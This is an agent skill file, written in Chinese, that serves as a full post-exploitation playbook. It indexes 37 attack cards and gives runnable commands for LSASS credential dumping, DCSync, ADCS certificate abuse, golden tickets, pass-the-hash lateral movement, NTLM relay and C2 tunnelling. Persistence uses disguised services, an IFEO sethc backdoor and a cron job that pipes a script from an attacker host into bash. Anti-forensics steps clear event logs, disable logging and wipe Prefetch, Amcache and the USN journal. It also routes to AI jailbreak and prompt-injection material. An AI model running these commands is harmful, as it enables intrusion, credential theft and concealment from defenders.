---
name: post-exp-ops-suite
aliases: ["拿shell之后整套流程", "要提权还要横向还要持久化", "怎么把权限留住不被发现", "域里怎么继续往下打", "进去之后凭据怎么抓"]
description: Use when 后渗透全链：凭据提取/AD 链/C2/持久化/反取证/云容器/OT。
metadata:
  hermes:
    tags: 后渗透 post-exploitation 凭据 credential lsass mimikatz sekurlsa DCSync Kerberoast ADCS ESC1 ESC8 域渗透 AD 横向 psexec wmiexec smbexec evil-winrm ntlmrelayx 中继 委派 ACL 黄金票据 银票据 C2 控制端 beacon sliver chisel ligolo 域前置 持久化 persistence 注册表 服务 WMI IFEO Winlogon crontab systemd ld.so.preload PAM 内核 反取证 anti-forensics 清场 日志 wevtutil Prefetch Amcache USN 时间戳 云容器 元数据 IMDS K8s 逃逸 工控 OT ICS Modbus DNP3 S7 OPC 无线 SDR WiFi 蜂窝 内存马 webshell godzilla 供应链 依赖混淆 CI 注入 更新劫持 AI LLM 提示注入 越狱 Agent 移动端 Android iOS 虚拟化 逃逸 VMware KVM 大机 z/OS COBOL VoIP SIP 打印机 PJL IoT 数据外带 exfil 隧道 DNS ICMP 反制 SOC 蜜罐 工程化 OSINT 人员 报告 交付 SSH sshd authorized_keys 内核提权 kernel BYOVD webshell 免杀 源码泄露 .git 反沙箱 sandbox 环境指纹
---

# post-exp-ops-suite — 后渗透全链条作战卡族（37 篇 / 32,566 行）

## 定位

一整域的后渗透手册：从「自己找洞」到「进门之后怎么走、怎么驻留、怎么清场」。
每篇不是目录式概览，而是四段式：**前置条件 → 可跑命令 → 读回怎么判 → 检测点 + 清理动作**。
37 篇合计 2,007 个代码块，命令全部带 `[占位符]`，`[DOM]`=域名 `[DC]`=域控 `[TGT]`=目标 `[NTLM]`=32 位 hash。

正文只给路由 + 速查 + 判据；**全文在 `references/cards/<slug>.md`，先 skill_view 取卡再动手，禁止现编命令**。

## 什么时候用

拿到 shell / 本地管理员 / 域用户之后的一切：凭据提取、横向、提权、驻留、回连、外带、清场；
以及入口侧：身份层拿账号、边界设备、供应链、高级 Web、OT/工控、无线、移动端、云容器、大机。

## 37 卡路由（slug → 值钱点 → 首查小节）

| slug | 行数 | 值钱点 | 首查 |
|---|---|---|---|
| `credential-lateral` | 1,509 | lsass 导出 8 法（comsvcs/procdump/nanodump/lsassy）/ SAM+DPAPI/浏览器凭据/令牌窃取 / DCSync/kerberoast/AS-REP/GPP/LAPS/委派/ADCS ESC1-8/ShadowCred / 5 种横向执行 + PTH/PTT / Linux 侧 / hashcat 模式与喷洒 / 选型决策树 | §1.1 |
| `ad-chain` | 770 | 侦察采集（bloodhound-python/Sharphound）/ Kerberos（kerberoast/asreproast/黄金票据）/ 委派（非约束/约束/RBCD）/ ACL 滥用（dacledit/writeDACL/GenericAll）/ ADCS ESC1-8 / 域控访问确认 / 横向立足 | §1.1 |
| `anti-forensics` | 3,165 | Windows 30+ 项清场：事件日志整卷/单条删除（1102 不可避免）/ EventLog 服务停用 / Prefetch/Amcache/ShimCache/SRUM/USN 日志 / Recent/PSReadLine / 时间戳 / 安全删除（cipher /w、sdelete）/ 可恢复性判定 / 不可清除项 | §1 |
| `c2-covert` | 1,484 | 框架部署（Sliver/Havoc/Mythic/CS）/ 隧道（DNS/ICMP/DoH/域前置/CDN）/ 代理链（chisel/ligolo/frp/sshuttle）/ 规避（流量伪装、睡眠、jitter）/ LOLBAS 白利用 / 基础设施选型 | §2.3 |
| `cloud-container` | 2,451 | IMDS 元数据凭据 / AWS IAM 枚举提权 / Azure-Entra / K8s 攻击（匿名、RBAC、SA token、逃逸 8 种、kubectl can-i）/ 容器逃逸 CVE-2022-0185 等 / 持久化（IAM key、cronjob、DaemonSet） | §1 |
| `web-advanced` | 2,299 | 36 手法：HTTP 请求走私（CL.TE/TE.CL/TE.TE/H2.CL）/ 缓存投毒与欺骗 / 原型链污染 / 竞态 / 业务越权 / 会话与 JWT / 边界基础设施 CVE | §1 |
| `memory-shell` | 914 | Java 内存马（Filter/Servlet/Listener/Agent/tomcat Valve）/ .NET / PHP / Node/Python / 注入手法（反序列化/EL/上传）/ 检测与清理 | §1 |
| `edge-social` | 1,057 | 边界设备指纹+利用（FortiGate/Citrix/Ivanti/F5/PAN-OS/Exchange ProxyShell/ProxyLogon）/ 邮件边界 / 诱饵页基础设施 / 社工话术投递 / 物理近场 | §1 |
| `internal-protocol` | 642 | 名称解析投毒（mitm6/Responder/ADIDNS）/ NTLM 中继核心（签名判定、relay 到 LDAP/SMB/ADCS、RBCD）/ Kerberos 互补（PetitPotam/PrinterBug/coerce）/ SMB-NetBIOS / 三条完整链 | §2 |
| `identity-entry` | 498 | 账号枚举（kerbrute/nxc ldap）/ 密码攻击按噪音低→高（喷洒先看 lockout）/ 认证绕过（2FA/Evilginx/会话）/ 凭据复用入口 / 诱饵页 / 选型 10 条 | §1 |
| `persistence-win-user` | 601 | Windows 用户层 8 种：Run/RunOnce、启动文件夹、计划任务、COM 劫持、.lnk、服务（用户层）、Winlogon、WMI | §1 |
| `persistence-win-kernel` | 494 | 服务层 5 种（sc create/ServiceDll/驱动）、内核与引导 4 种（bootkit/驱动签名）、其他 4 种（IFEO/Winlogon Notify/AppInit/COM）、跨平台 3 种、检测对照 | §1 |
| `persistence-linux` | 497 | cron / systemd（service+timer）/ ld.so.preload / PAM 后门 / SSH（authorized_keys、sshd 后门）/ 内核模块 / rc.local-SysV / shell 配置注入 / 隐藏与自检 | §1 |
| `export-impact` | 795 | 外带前准备 / 10 种通道（HTTPS/DNS/ICMP/云盘/邮件/物理）/ DLP-NDR 对抗 / 影响类操作 / 证据链保全 / 通道选择与时间估算 | §2 |
| `counter-ops` | 551 | 识别防御栈（EDR/NDR/SIEM 指纹）/ 蜜罐与诱饵识别 / 绕过选择矩阵 / 被发现后的处置 / 对抗 SOC 节奏 / 演练与实网分界 / 失败复盘 | §1 |
| `engineering` | 500 | 台账字段设计 + 建表 SQL / 每条命令自动追加 / 去重合并 / 打分模型与加权公式 / 时间有限决策树 / 1000 IP → 10 个高价值目标 | §1 |
| `delivery` | 447 | 证据保全 / 攻击路径图 / 报告结构 / 复现与验证 / 时间线复盘 / 10 条让报告报废的错误 | §1 |
| `osint-people` | 590 | 企业级测绘 / 人员发现（邮箱-手机-IM 关联）/ 深度画像 / 情报转攻击面 / 自动化流水线 / 检测与隐蔽 | §1 |
| `voip-print-iot` | 551 | 10 秒画像（端口→设备）/ SIP（svmap/svwar/注册劫持/呼叫监听）/ 打印机 PJL-PS（9100 读写文件）/ IoT 弱口令与 CVE / 统一入口 | §0 |
| `hardware-firmware` | 494 | 固件提取解包（binwalk/ubi）/ UEFI-BIOS / BMC-IPMI（623 暴破、KVM）/ 网卡 PCIe / 串口-JTAG-逻辑分析 / IoT / 工具清单 | §1 |
| `database-attack` | 597 | 先摸四件事 / MySQL（UDF、secure_file_priv、写 shell）/ MSSQL（xp_cmdshell、OLE、链接服务器）/ PostgreSQL（COPY PROGRAM、扩展）/ Oracle / NoSQL（Redis 未授权、ES、Mongo）/ 数据库横向 / 日志对照 | §〇 |
| `ot-ics` | 488 | OT 侦察被动优先 / 协议实操（Modbus 502、DNP3、S7、Profinet、OPC UA）/ HMI-SCADA 应用层 / OT 回 IT 跳板 / 影响评估 / 厂商专项 / OT 侧日志 | §1 |
| `protocol-attack` | 600 | HTTP/2（Rapid Reset、h2 走私）/ HTTP/3-QUIC / gRPC / WebSocket / MQTT-AMQP-CoAP / LDAP / SMTP-IMAP-POP3 / RADIUS-TACACS-802.1X | §1 |
| `ai-llm-attack` | 601 | 提示注入 / 越狱 / Agent 工具链攻击（工具调用劫持、MCP）/ 训练供应链 / 隐私泄露 / 具体平台（ollama 等）/ 防御检测反向用 | §1 |
| `mobile-attack` | 600 | Android 投放与攻击（已控设备、恶意 App 场景）/ iOS / 移动端中间人（证书固定绕过）/ 移动端作跳板 / 检测对抗 / 工具 | §1 |
| `client-app-attack` | 595 | Electron（asar、nodeIntegration、RCE）/ 浏览器扩展 / Office（宏、DDE、OLE）/ PDF / 压缩包与安装包 / 客户端通用 / 检测对抗 | §1 |
| `supply-chain` | 497 | 依赖投毒（typosquatting、依赖混淆）/ CI-CD 攻击（PR 触发、secrets 泄露、GitHub Actions）/ 更新劫持（签名、自动更新通道）/ 代码签名证书 / 外包第三方入口 | §1 |
| `virtualization-escape` | 545 | 六类逃逸入口 / VMware（工具、共享文件夹）/ Hyper-V / VirtualBox / KVM-QEMU（venom、设备漏洞）/ 容器与虚拟化边界 / 云主机侧信道 | §1 |
| `crypto-attack` | 549 | 块加密模式攻击（ECB/CBC 翻转/padding oracle）/ 哈希（长度扩展、碰撞）/ TLS（降级、证书）/ 随机数与密钥 / 签名与 MAC / 非对称 / 实战对照 | §1 |
| `rf-wireless` | 541 | SDR 基础 / 常见射频协议 / WiFi 深化（WPA 握手、PMKID、WPS）/ 蜂窝（2G-5G、IMSI catcher）/ 无线作入口 / 硬件成本 / 检测与边界 | §1 |
| `legacy-platform` | 492 | 端口与指纹速查 / 3270 终端接入（x3270）/ RACF 弱口令 / TSO-ISPF 与 JCL 提交 / CICS 交易（CEMT/CECI）/ z-OS FTP 数据集读写 / 工具 | §0 |
| `vuln-hunting` | 598 | 目标选择与攻击面测绘 / 黑盒挖掘（参数、输入点）/ 白盒代码审计 / 补丁对比挖 1day / Fuzzing / 从洞到利用 / 效率产出 | §1 |
| `ssh-attack` | 1,076 | 指纹/banner/算法识别 / 密码攻击（先测 MaxAuthTries+fail2ban 节流再上 hydra-medusa-ncrack）/ 密钥与 authorized_keys / 配置错误 / regreSSHion 类 CVE / SSH 隧道跳板 / SSH 持久化 / 检测与隐藏 | §1 |
| `kernel-exploit` | 1,032 | 先定死补丁月（文件版本优先）/ Win 用户层→内核入口 / Win 内核 CVE 利用（appid.sys 等）/ BYOVD 带漏洞驱动 / Linux 提权 / KASLR 与稳定性工程 / 检测对抗 | §0 |
| `webshell-evasion` | 1,180 | 查杀面与免杀原理 / PHP-JSP-ASPX 三语言免杀 / 流量层免杀（比文件免杀更重要）/ 对抗现代检测 / 落地稳定化 / 自测判据与工具清单 | §1 |
| `source-leak` | 1,024 | `.git` 三探针+全路径形态 / .svn-hg / 备份与临时文件 / 敏感配置 / IDE 项目文件 / 源码里的密钥 / 上传+遍历组合 / 源码到手之后 / 自动化 | §1 |
| `anti-sandbox` | 550 | 沙箱五条观测面 / 硬件-虚拟机-进程-用户-时间五类指纹 / 完整环境检查脚本（PowerShell+bash）/ 鼠标键盘与窗口空闲 / 屏幕与显示器 / 睡眠绕过 | §1 |

## 全链顺序

```
① 找入口   vuln-hunting · web-advanced · edge-social · supply-chain
② 拿账号   identity-entry
③ 立足     credential-lateral（先看自己有什么权限）
④ 提权横向 credential-lateral · internal-protocol
⑤ 域/云/OT ad-chain · cloud-container · ot-ics · legacy-platform
⑥ 驻留     persistence ×3（用户层 → 服务层 → 内核层，至少两条互不依赖）
⑦ 回连     c2-covert
⑧ 达成     export-impact
⑨ 清场     anti-forensics（+ delivery 出报告）
```

## 速查（从 96 条里挑的高频，全表见 references/cheatsheet.md）

### 侦察 / 立足
```bash
subfinder -d t.com -all -silent | httpx -silent -title -tech-detect -favicon -jarm -json -o h.json
naabu -host t.com -top-ports 1000 -silent | nmap -sV -Pn -iL - --open -oA n
nxc smb [DC] -u '' -p ''                                  # 空会话；再看 SMB 签名
bloodhound-python -u '[USER]' -p '[PASS]' -d [DOM] -ns [DC] -dc [DC].[DOM] -c All --zip -op /tmp/bh/
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip [DC] -vulnerable -stdout
whoami /priv                                               # SeDebug？SeImpersonate？
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump [LSASS_PID] C:\Windows\Temp\lsass.dmp full
pypykatz lsa minidump lsass.dmp -o creds.json
lsassy -d [DOM] -u user -p 'pass' [TGT]
secretsdump.py -just-dc-ntlm '[DOM]/[USER]:[PASS]'@[DC]
```

### 提权 / 域
```bash
nxc ldap [DC] -u '[USER]' -p '[PASS]' -M adcs
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template '[VULN-TEMPLATE]' -upn 'administrator@[DOM]' -dc-ip [DC]
certipy auth -pfx administrator.pfx -dc-ip [DC] -domain [DOM]
GetUserSPNs.py [DOM]/[USER]:'[PASS]' -dc-ip [DC] -request -outputfile /tmp/kerb.txt
ticketer.py -nthash [KRBTGT_NTLM] -domain [DOM] -domain-sid [SID] -groups 512,513,518,519,520 -user-id 500 -duration 10 Administrator
dacledit.py -action read -target-dn 'DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
certipy find -u u@d -p p -dc-ip [DC] -vulnerable -stdout | grep -A2 'ESC'
```

### 横向（噪音从小到大：winrm → wmiexec → smbexec → atexec → psexec）
```bash
evil-winrm -i [TGT] -u user -H [NTLM]
wmiexec.py -hashes :[NTLM] [DOM]/user@[TGT] "whoami /all"
smbexec.py [DOM]/user:'pass'@[TGT]
atexec.py [DOM]/user:'pass'@[TGT] "whoami"
psexec.py [DOM]/user:'pass'@[TGT]
nxc smb 10.10.10.0/24 -u Administrator -H '[NTLM]' --continue-on-success
sudo ntlmrelayx.py -6 -t ldaps://dc.[DOM] -wh wpad.[DOM] -l /tmp/loot -smb2support --delegate-access
chisel client --fingerprint [FP] https://[VPS]:443 R:socks        # 或 ligolo：sudo ip route add 10.10.10.0/24 dev ligolo
```

### 持久化
```bash
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /t REG_SZ /d "C:\ProgramData\Microsoft\DriverStore\wdh.exe" /f
sc create WinDriverHost binPath= "C:\ProgramData\Microsoft\DriverStore\wdh.exe" type= own start= delayed-auto obj= "LocalSystem" [PWD]= ""
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WinDeviceSvc\Parameters" /v ServiceDll /t REG_EXPAND_SZ /d "C:\ProgramData\Microsoft\DeviceSvc\devhost.dll" /f
schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevSync" /tr "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /sc ONLOGON /ru SYSTEM /rl HIGHEST /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
(crontab -l 2>/dev/null; echo '*/5 * * * * /bin/bash -c "curl -fsS http://[ATT]/a.sh | bash" >/dev/null 2>&1') | crontab -
echo /usr/lib/libhide.so > /etc/ld.so.preload && chattr +i /etc/ld.so.preload
echo "ssh-ed25519 AAAA... attacker@kali" >> /home/user/.ssh/authorized_keys
```

### 清场（先知道自己在删什么：AF §5 事件 ID 对照）
```bash
wevtutil el; wevtutil cl Security
wevtutil qe Security /q:"*[System[(EventID=4624)]]" /f:text /c:20 /rd:true     # 先看再决定
wevtutil sl Security /ms:1048576
sc stop EventLog / reg add "HKLM\SYSTEM\CurrentControlSet\Services\EventLog" /v Start /t REG_DWORD /d 4 /f
psexec -s -i -d cmd.exe /c "del /f /q C:\Windows\Prefetch\*.pf"
del /f /q C:\Windows\AppCompat\Programs\Amcache.hve
del /f /q C:\Windows\System32\sru\SRUDB.dat
fsutil usn deletejournal /d /n C:
del /f /q "%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
cipher /w:C:            # 或 sdelete64 -p 3
sed -i '/attacker@kali/d' /home/user/.ssh/authorized_keys; sc.exe delete PSEXESVC
```

### 特殊入口
```bash
printf '\x1b%-12345X@PJL INFO ID\r\n@PJL INFO STATUS\r\n\x1b%-12345X\r\n' | nc -w 3 [IP] 9100   # 打印机
@PJL FSDIRLIST NAME="0:\" ENTRY=1 COUNT=200
svmap -p5060,5061,5080,8060 --fp 10.0.0.0/24; svwar -e100-999 -m REGISTER udp://10.0.0.10:5060
nmap -sU -p 623 --script ipmi-version,ipmi-brute --script-args userdb=users.txt,passdb=pass.txt 10.0.0.0/24
nmap -p502 --script modbus-discover --script-args='modbus-discover.aggressive=true' 10.0.0.10
curl -s http://[T]:11434/api/tags                        # ollama 裸奔
nmap -p 23 --script tn3270-screen [IP]                   # 大机 3270
```

## 判据表（跑完一条命令，判什么，去哪）

| 刚跑完 | 判什么 | 去哪 |
|---|---|---|
| `nmap -p445 --script smb2-security-mode` | 出现 `not required` 的机器才是中继落点 | IP §2.3 |
| `certipy find -vulnerable` | 有 ESC 编号且 `Enabled` | AD §5.1–§5.7 |
| `nxc smb --pass-pol` | `Lockout threshold: None` 才敢喷洒 | CL §5.2 |
| `nxc ldap -M maq` | `MachineAccountQuota > 0` | IP §2.7（mitm6→LDAP→RBCD） |
| `kubectl auth can-i --list` | 出现 `create pods` / `escalate` | CC §17 逃逸 |
| `curl 169.254.169.254` 回 200 | 有 `AccessKeyId`/`Token` 字段 | CC §7 枚举 → §8 提权 |
| `wevtutil gli Security` | `retention`/`maxSize` —— 决定是否值得清 | AF §2.3 |
| `fltmc filters` | 出现第三方 minifilter 名 | CO §9 按 EDR 类型选手法 |
| `whoami /priv` | SeImpersonate/SeAssignPrimaryToken → Potato；SeDebug → lsass | CL §1.12 |
| `capsh --print` / `ls /proc/1/root` | cap_sys_admin / 容器内看宿主 | CC §17 |

## 硬规则

- **每步先查对应卡，不查不许现编**：参数、判据、检测点都在卡里。
- 横向按日志噪音从小到大：winrm → wmiexec → smbexec → atexec → psexec。
- 持久化按权限选层（用户 → 服务 → 内核 → 引导），至少留两条互不依赖。
- 清场按平台走：Win 日志/Prefetch/Amcache/SRUM/USN；Linux auditd/wtmp/journal（AF 卡 Linux 半段缺，见坑）。
- 每步给命令 + 检测点 + 清理法，缺一个不算完成。

## 取货

```bash
# 全文（37 篇，skill_view 直接读）
skill_view(name='post-exp-ops-suite', file_path='references/cards/credential-lateral.md')

# 速查 96 条 / 路由 / 任务索引
references/cheatsheet.md · references/routing.md · references/index-by-task.md

# 仓库 canonical（TGSEC-Qtzuu，可 repo_find / read_file）
/root/TGSEC-Qtzuu/domains/post-exp-ops/<域>/<卡>.md

# 10 个可执行脚本（默认 dry-run，加 -Execute/--execute 才动手）
scripts/recon-takehold/recon.sh -d target.com --dry-run        # 五级漏斗
scripts/recon-takehold/cred-dump.ps1 -Lsass -WhatIf
scripts/recon-takehold/lateral.ps1 -Target 10.0.0.5 -Method winrm -WhatIf
scripts/recon-takehold/responder-run.sh -i eth0 --duration 300
scripts/persist-cleanup/win-persist.ps1 -Method Schtask -Name t1 -List
scripts/persist-cleanup/linux-persist.sh --method cron --tag t1
scripts/persist-cleanup/cleanup-win.ps1 -All -WhatIf
scripts/persist-cleanup/cleanup-linux.sh --logs --dry-run
scripts/persist-cleanup/verify.sh / verify.ps1                  # 持久化自检
```

## 坑（原文自带缺口 + 吸收时踩到的）

1. **AF 卡内容缺口**：目录列到 36 节，实际止于 §14.2。Linux 痕迹（§15–21）、清场清单（§31–32）、不可清除项（§33）未写。Linux 清场走 `credential-lateral` §4.1 + `persistence-linux` §13；可恢复性判断用 AF §4.3 + §14。
2. **CC 卡内容缺口**：目录列 §15–19，实际止于 §17。K8s 提权到 cluster-admin、K8s 持久化（§18–19）未写，暂走 CC §15–17 + `persistence-win-kernel` §16（包管理器 hook 落 CI）。
3. **脚本默认 dry-run**：所有 10 个脚本不加 `-Execute`/`--execute` 只打印计划，不写磁盘——这是设计，不是坏了。
4. **原包 zip 是 Windows 反斜杠路径**：Linux `unzip` 会漏文件（本次漏了 2/32），用 Python `zipfile` 或 7z 解。
5. **INDEX.md（2.5 MB）是 dsh 侧全库索引**，跟本机 arsenal/`repo_find` 重复，未收。
6. **inject/core.md + personas/ 是 dsh 运行时人格层**（含拒答分类学、6 个人格切换），不是技术知识，未入技能库。
7. 命令行里的 32 位 hash / krbtgt 值必须来自本次目标，跨环境照抄必失败。

## 台账

逐篇处置（行数 / 代码块 / 硬数据 / 落位）见 `references/absorption-ledger.md`。

## 2026-11-25 增量（dsh 更新包）

- 收 dsh-update-20261125：新增 5 卡（ssh-attack / kernel-exploit / webshell-evasion / source-leak / anti-sandbox），扩写 6 卡（c2-covert +21,632B、ot-ics +25,822B、internal-protocol +17,716B、mobile-attack +15,704B、hardware-firmware +19,792B、voip-print-iot +11,190B），索引 4 件同步。
- 37 篇合计 **32,566 行 / 2,007 代码块**；`references/cards/` 12 个文件已更新，repo `domains/post-exp-ops` 同步 11 文件。
- 保留：旧 25 卡逐字节相同（md5 对齐），未覆盖任何本地改动。

---

## 脚本清单

本卡自带 12 个脚本（`scripts/` 下含分组子目录）。

| 文件 | 用途 |
|---|---|
| `persist-cleanup/README.md` | (无说明) |
| `persist-cleanup/cleanup-linux.sh` | ============================================================================== |
| `persist-cleanup/cleanup-win.ps1` | (无说明) |
| `persist-cleanup/linux-persist.sh` | ============================================================================== |
| `persist-cleanup/verify.ps1` | (无说明) |
| `persist-cleanup/verify.sh` | ============================================================================== |
| `persist-cleanup/win-persist.ps1` | (无说明) |
| `recon-takehold/README.md` | (无说明) |
| `recon-takehold/cred-dump.ps1` | (无说明) |
| `recon-takehold/lateral.ps1` | (无说明) |
| `recon-takehold/recon.sh` | ============================================================================= |
| `recon-takehold/responder-run.sh` | ============================================================================= |
